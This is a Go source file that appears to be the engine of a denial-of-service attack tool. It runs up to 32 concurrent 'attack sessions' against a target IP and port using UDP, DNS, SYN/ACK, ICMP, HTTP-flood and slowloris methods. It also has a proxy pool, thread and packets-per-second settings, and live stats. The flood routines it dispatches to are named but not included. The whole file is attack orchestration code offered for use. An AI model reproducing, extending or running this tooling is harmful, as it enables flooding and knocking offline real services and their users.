package engine

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

var (
	ErrAlreadyRunning = errors.New("already running")
	ErrMaxSessions    = errors.New("too many concurrent sessions")
)

// MaxSessions caps how many attacks can run at once.
const MaxSessions = 32

const maxDoneSessions = 64

const (
	stateIdle = iota
	stateRunning
	stateStopping
)

// Config is a fully resolved attack description. IP must be a v4 literal.
type Config struct {
	Target      string
	IP          string
	Port        int
	Method      string
	DurationS   int
	Threads     int
	PPS         int
	PayloadSize int
	UseTLS      bool
	HTTPMethod  string
	Path        string
	HostHeader  string
	UserAgent   string
}

type counters struct {
	sent   atomic.Uint64
	bytes  atomic.Uint64
	errors atomic.Uint64
	active atomic.Uint64
}

func (c *counters) reset() {
	c.sent.Store(0)
	c.bytes.Store(0)
	c.errors.Store(0)
	c.active.Store(0)
}

// Session is one running attack with its own counters, limiter, and workers.
type Session struct {
	id   string
	cfg  Config
	pool *ProxyPool

	mu          sync.Mutex
	state       int
	cancel      context.CancelFunc
	wg          sync.WaitGroup
	samplerDone chan struct{}
	stopped     chan struct{}
	started     time.Time
	elapsed     int64

	stats   counters
	ratePPS atomic.Uint64
	rateBPS atomic.Uint64
	lim     *limiter
}

// SessionSnapshot is the JSON view of one session.
type SessionSnapshot struct {
	ID        string `json:"id"`
	Running   bool   `json:"running"`
	Method    string `json:"method"`
	Target    string `json:"target"`
	Port      int    `json:"port"`
	DurationS int    `json:"duration_s"`
	ElapsedS  int64  `json:"elapsed_s"`
	Sent      uint64 `json:"sent"`
	Bytes     uint64 `json:"bytes"`
	Errors    uint64 `json:"errors"`
	Active    uint64 `json:"active"`
	PPS       uint64 `json:"pps"`
	BPS       uint64 `json:"bps"`
	StartedMS int64  `json:"started_ms"`
	StoppedMS int64  `json:"stopped_ms,omitempty"`
}

// Snapshot is the aggregate view served by GET /api/stats.
type Snapshot struct {
	Running  bool   `json:"running"`
	Method   string `json:"method"`
	Target   string `json:"target"`
	ElapsedS int64  `json:"elapsed_s"`
	Sent     uint64 `json:"sent"`
	Bytes    uint64 `json:"bytes"`
	Errors   uint64 `json:"errors"`
	Active   uint64 `json:"active"`
	PPS      uint64 `json:"pps"`
	BPS      uint64 `json:"bps"`
}

// Engine owns the proxy pool and every attack session.
type Engine struct {
	mu        sync.Mutex
	active    map[string]*Session
	done      []SessionSnapshot
	proxyText string
	pool      *ProxyPool
}

func New() *Engine {
	return &Engine{
		active: make(map[string]*Session),
		pool:   NewProxyPool(),
	}
}

func normalize(cfg Config) Config {
	cfg.Target = strings.TrimSpace(cfg.Target)
	if cfg.Threads < 1 {
		cfg.Threads = 1
	}
	if cfg.PayloadSize <= 0 {
		cfg.PayloadSize = 1024
	}
	if cfg.PayloadSize > 65507 {
		cfg.PayloadSize = 65507
	}
	if cfg.HTTPMethod == "" {
		cfg.HTTPMethod = "GET"
	}
	cfg.HTTPMethod = strings.ToUpper(cfg.HTTPMethod)
	if cfg.Path == "" {
		cfg.Path = "/"
	}
	if !strings.HasPrefix(cfg.Path, "/") {
		cfg.Path = "/" + cfg.Path
	}
	if cfg.Port == 0 {
		if cfg.Method == "dns" {
			cfg.Port = 53
		} else {
			cfg.Port = 80
		}
	}
	return cfg
}

// Run starts a new attack session and returns its id. Sessions run concurrently.
func (e *Engine) Run(cfg Config) (string, error) {
	cfg = normalize(cfg)

	e.mu.Lock()
	defer e.mu.Unlock()
	if len(e.active) >= MaxSessions {
		return "", ErrMaxSessions
	}
	id := e.nextIDLocked()
	s := &Session{
		id:   id,
		cfg:  cfg,
		pool: e.pool,
		lim:  newLimiter(cfg.PPS),
	}
	if err := s.start(); err != nil {
		return "", err
	}
	e.active[id] = s
	if cfg.DurationS > 0 {
		go e.autoStop(s)
	}
	return id, nil
}

func (e *Engine) nextIDLocked() string {
	for {
		if id := newSessionID(); id != "" {
			if _, taken := e.active[id]; !taken {
				return id
			}
		}
	}
}

func newSessionID() string {
	var b [4]byte
	if _, err := rand.Read(b[:]); err != nil {
		return ""
	}
	return hex.EncodeToString(b[:])
}

func (e *Engine) autoStop(s *Session) {
	timer := time.NewTimer(time.Duration(s.cfg.DurationS) * time.Second)
	defer timer.Stop()
	select {
	case <-timer.C:
		e.finish(s)
	case <-s.stopped:
	}
}

// finish stops s, archives its final snapshot, and drops it from the active set.
func (e *Engine) finish(s *Session) {
	s.Stop()
	snap := s.Snapshot()
	snap.StoppedMS = time.Now().UnixMilli()

	e.mu.Lock()
	if cur, ok := e.active[s.id]; ok && cur == s {
		delete(e.active, s.id)
		e.done = append(e.done, snap)
		if len(e.done) > maxDoneSessions {
			e.done = e.done[len(e.done)-maxDoneSessions:]
		}
	}
	e.mu.Unlock()
}

// Stop stops one session by id, or every running session when id is empty.
func (e *Engine) Stop(id string) error {
	if id == "" {
		e.mu.Lock()
		list := make([]*Session, 0, len(e.active))
		for _, s := range e.active {
			list = append(list, s)
		}
		e.mu.Unlock()
		for _, s := range list {
			e.finish(s)
		}
		return nil
	}

	e.mu.Lock()
	s := e.active[id]
	e.mu.Unlock()
	if s == nil {
		return fmt.Errorf("no running session %q", id)
	}
	e.finish(s)
	return nil
}

// Sessions returns active sessions plus archived (stopped) ones, oldest first.
func (e *Engine) Sessions() []SessionSnapshot {
	e.mu.Lock()
	active := make([]*Session, 0, len(e.active))
	for _, s := range e.active {
		active = append(active, s)
	}
	done := append([]SessionSnapshot(nil), e.done...)
	e.mu.Unlock()

	out := make([]SessionSnapshot, 0, len(active)+len(done))
	for _, s := range active {
		out = append(out, s.Snapshot())
	}
	out = append(out, done...)
	sort.Slice(out, func(i, j int) bool { return out[i].StartedMS < out[j].StartedMS })
	return out
}

// Forget drops one archived session. Active sessions cannot be forgotten.
func (e *Engine) Forget(id string) bool {
	e.mu.Lock()
	defer e.mu.Unlock()
	for i := range e.done {
		if e.done[i].ID == id {
			e.done = append(e.done[:i], e.done[i+1:]...)
			return true
		}
	}
	return false
}

// ForgetStopped drops every archived session.
func (e *Engine) ForgetStopped() int {
	e.mu.Lock()
	n := len(e.done)
	e.done = nil
	e.mu.Unlock()
	return n
}

// Snapshot aggregates every running session.
func (e *Engine) Snapshot() Snapshot {
	list := e.Sessions()
	out := Snapshot{}
	running := 0
	for _, s := range list {
		if !s.Running {
			continue
		}
		running++
		out.Sent += s.Sent
		out.Bytes += s.Bytes
		out.Errors += s.Errors
		out.Active += s.Active
		out.PPS += s.PPS
		out.BPS += s.BPS
		if s.ElapsedS > out.ElapsedS {
			out.ElapsedS = s.ElapsedS
		}
		if running == 1 {
			out.Method, out.Target = s.Method, s.Target
		} else {
			out.Method, out.Target = "multi", ""
		}
	}
	out.Running = running > 0
	return out
}

func (e *Engine) SetProxies(text string) (valid, invalid int) {
	valid, invalid = e.pool.SetText(text)
	e.mu.Lock()
	e.proxyText = text
	e.mu.Unlock()
	return valid, invalid
}

func (e *Engine) ProxyText() string {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.proxyText
}

func (e *Engine) ProxyCount() int {
	return e.pool.Len()
}

func (s *Session) start() error {
	ctx, cancel := context.WithCancel(context.Background())
	s.cancel = cancel
	s.stats.reset()
	s.ratePPS.Store(0)
	s.rateBPS.Store(0)
	s.started = time.Now()
	s.elapsed = 0
	s.state = stateRunning
	s.samplerDone = make(chan struct{})
	s.stopped = make(chan struct{})
	go s.sampler(ctx, s.samplerDone)

	var err error
	switch s.cfg.Method {
	case "udp":
		s.startUDP(ctx, s.cfg)
	case "dns":
		s.startDNS(ctx, s.cfg)
	case "syn", "ack":
		err = s.startTCPRaw(ctx, s.cfg)
	case "icmp":
		err = s.startICMP(ctx, s.cfg)
	case "http":
		s.startHTTP(ctx, s.cfg)
	case "slowloris":
		s.startSlowloris(ctx, s.cfg)
	default:
		err = fmt.Errorf("unknown method %q", s.cfg.Method)
	}
	if err != nil {
		cancel()
		<-s.samplerDone
		s.state = stateIdle
		return err
	}
	return nil
}

// Stop cancels every worker, waits for them to exit, and returns the session to idle.
func (s *Session) Stop() error {
	s.mu.Lock()
	switch s.state {
	case stateIdle:
		s.mu.Unlock()
		return nil
	case stateStopping:
		ch := s.stopped
		s.mu.Unlock()
		<-ch
		return nil
	}
	s.state = stateStopping
	cancel := s.cancel
	s.mu.Unlock()

	cancel()
	s.wg.Wait()
	<-s.samplerDone

	s.mu.Lock()
	if s.state != stateIdle {
		s.elapsed = int64(time.Since(s.started) / time.Second)
		s.ratePPS.Store(0)
		s.rateBPS.Store(0)
		s.stats.active.Store(0)
		s.state = stateIdle
		close(s.stopped)
	}
	s.mu.Unlock()
	return nil
}

func (s *Session) Snapshot() SessionSnapshot {
	s.mu.Lock()
	state := s.state
	cfg := s.cfg
	elapsed := s.elapsed
	started := s.started
	s.mu.Unlock()

	snap := SessionSnapshot{
		ID:        s.id,
		Running:   state == stateRunning,
		Method:    cfg.Method,
		Target:    cfg.Target,
		Port:      cfg.Port,
		DurationS: cfg.DurationS,
		Sent:      s.stats.sent.Load(),
		Bytes:     s.stats.bytes.Load(),
		Errors:    s.stats.errors.Load(),
		Active:    s.stats.active.Load(),
		PPS:       s.ratePPS.Load(),
		BPS:       s.rateBPS.Load(),
		StartedMS: started.UnixMilli(),
	}
	if state == stateRunning || state == stateStopping {
		snap.ElapsedS = int64(time.Since(started) / time.Second)
	} else {
		snap.ElapsedS = elapsed
	}
	return snap
}

func (s *Session) sampler(ctx context.Context, done chan struct{}) {
	defer close(done)
	ticker := time.NewTicker(time.Second)
	defer ticker.Stop()

	last := time.Now()
	var lastSent, lastBytes uint64
	for {
		select {
		case <-ctx.Done():
			return
		case now := <-ticker.C:
			sent := s.stats.sent.Load()
			bytes := s.stats.bytes.Load()
			dt := now.Sub(last).Seconds()
			if dt <= 0 {
				continue
			}
			s.ratePPS.Store(uint64(float64(sent-lastSent)/dt + 0.5))
			s.rateBPS.Store(uint64(float64(bytes-lastBytes)/dt + 0.5))
			lastSent, lastBytes = sent, bytes
			last = now
		}
	}
}

// limiter implements a packets-per-second budget with a per-second window.
// The window and counter live in one atomic so a rollover never loses an increment.
type limiter struct {
	pps   uint64
	state atomic.Uint64 // high 32 bits: unix second, low 32 bits: count
}

func newLimiter(pps int) *limiter {
	if pps < 0 {
		pps = 0
	}
	return &limiter{pps: uint64(pps)}
}

// acquire blocks until a packet may be sent or the context is cancelled.
func (l *limiter) acquire(ctx context.Context) bool {
	if ctx.Err() != nil {
		return false
	}
	if l == nil || l.pps == 0 {
		return true
	}
	for {
		if ctx.Err() != nil {
			return false
		}
		now := uint64(time.Now().Unix()) & 0xffffffff
		s := l.state.Load()
		sec := s >> 32
		count := s & 0xffffffff
		if sec != now {
			if l.state.CompareAndSwap(s, now<<32) {
				continue
			}
			continue
		}
		if count >= l.pps {
			d := time.Until(time.Unix(int64(now)+1, 0))
			if d <= 0 {
				continue
			}
			if d > 50*time.Millisecond {
				d = 50 * time.Millisecond
			}
			timer := time.NewTimer(d)
			select {
			case <-ctx.Done():
				timer.Stop()
				return false
			case <-timer.C:
			}
			continue
		}
		if l.state.CompareAndSwap(s, s+1) {
			return true
		}
	}
}

func sleepCtx(ctx context.Context, d time.Duration) bool {
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}
